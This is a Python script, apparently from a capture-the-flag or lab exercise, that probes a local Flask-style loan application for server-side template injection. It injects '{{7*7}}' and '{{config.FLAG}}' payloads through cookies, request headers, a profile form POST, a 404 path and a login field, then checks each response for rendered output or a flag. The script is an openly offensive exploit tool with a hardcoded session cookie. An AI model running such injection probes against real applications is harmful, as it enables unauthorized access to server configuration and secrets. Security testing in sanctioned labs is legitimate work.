import requests

TARGET = "http://127.0.0.1:32789"
HOME_URL = TARGET + "/home"
PROFILE_URL = TARGET + "/profile"
VALID_COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "name": "John",
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

def check_home(cookie_dict):
    """Check if /home renders SSTI from cookie/header context"""
    try:
        r = requests.get(HOME_URL, cookies=cookie_dict, timeout=10)
        has_49 = ">49<" in r.text or "> 49 <" in r.text
        has_flag = "flag{" in r.text.lower() or "ctf{" in r.text.lower()
        return r.status_code, len(r.text), has_49, has_flag, r.text[:300]
    except Exception as e:
        return None, None, False, False, str(e)

# Test 1: Cookie value injection
print("[*] Test 1: Cookie value SSTI injection...")
cookie_tests = [
    ("baseline", VALID_COOKIE.copy()),
    ("custom_ssti", {**VALID_COOKIE, "custom": "{{7*7}}"}),
    ("session_ssti_suffix", {**VALID_COOKIE, "session": VALID_COOKIE["session"] + ".{{7*7}}"}),
    ("ssti_in_new_cookie", {**VALID_COOKIE, "x": "{{config.FLAG}}"}),
]

for name, ck in cookie_tests:
    status, length, has_49, has_flag, snippet = check_home(ck)
    print(f"  {name:<25} -> {status} len={length} has49={has_49} has_flag={has_flag}")
    if has_49 or has_flag:
        print(f"    [!!!] RENDER DETECTED! Snippet: {snippet[:200]}")

# Test 2: Header injection on GET /home
print("\n[*] Test 2: Header SSTI injection on GET /home...")
header_tests = [
    ("User-Agent", "{{7*7}}"),
    ("Referer", "{{7*7}}"),
    ("Accept-Language", "{{7*7}}"),
    ("X-Forwarded-For", "{{7*7}}"),
    ("X-Custom-Header", "{{7*7}}"),
    ("Cookie-Extra", "{{config.FLAG}}"),
]

for hdr_name, hdr_val in header_tests:
    try:
        r = requests.get(HOME_URL, cookies=VALID_COOKIE, headers={hdr_name: hdr_val}, timeout=10)
        has_49 = ">49<" in r.text or "> 49 <" in r.text
        has_flag = "flag{" in r.text.lower()
        reflected = hdr_val in r.text
        print(f"  {hdr_name:<20}={hdr_val:<20} -> {r.status_code} len={len(r.text)} has49={has_49} reflected={reflected}")
        if has_49 or has_flag:
            print(f"    [!!!] RENDER! Snippet: {r.text[:200]}")
    except Exception as e:
        print(f"  {hdr_name:<20} -> ERROR: {e}")

# Test 3: POST /profile with SSTI in custom header (maybe error message reflects it)
print("\n[*] Test 3: POST /profile with SSTI in headers...")
for hdr_name, hdr_val in [("X-Custom", "{{7*7}}"), ("Referer", "{{config.FLAG}}")]:
    try:
        r = requests.post(PROFILE_URL, data=BASE_DATA, cookies=VALID_COOKIE, 
                         headers={hdr_name: hdr_val}, allow_redirects=False, timeout=10)
        print(f"  POST {hdr_name}={hdr_val:<20} -> {r.status_code} len={len(r.text)}")
        if r.status_code == 500:
            print(f"    500 body: {r.text[:200]}")
    except Exception as e:
        print(f"  POST {hdr_name} -> ERROR: {e}")

# Test 4: Check if error pages reflect header/cookie values
print("\n[*] Test 4: Error page reflection check...")
try:
    # Trigger a 404 with SSTI in path
    r = requests.get(TARGET + "/nonexistent_{{7*7}}", cookies=VALID_COOKIE, timeout=10)
    reflected = "{{7*7}}" in r.text or "7*7" in r.text
    print(f"  404 path reflection: reflected={reflected} status={r.status_code}")
    
    # Trigger 405 with SSTI in header
    r = requests.post(TARGET + "/login", data={"username": "{{7*7}}"}, cookies=VALID_COOKIE, timeout=10)
    reflected = "{{7*7}}" in r.text
    print(f"  POST /login reflection: reflected={reflected} status={r.status_code}")
except Exception as e:
    print(f"  Error page test -> ERROR: {e}")

print("\n[*] Done.")
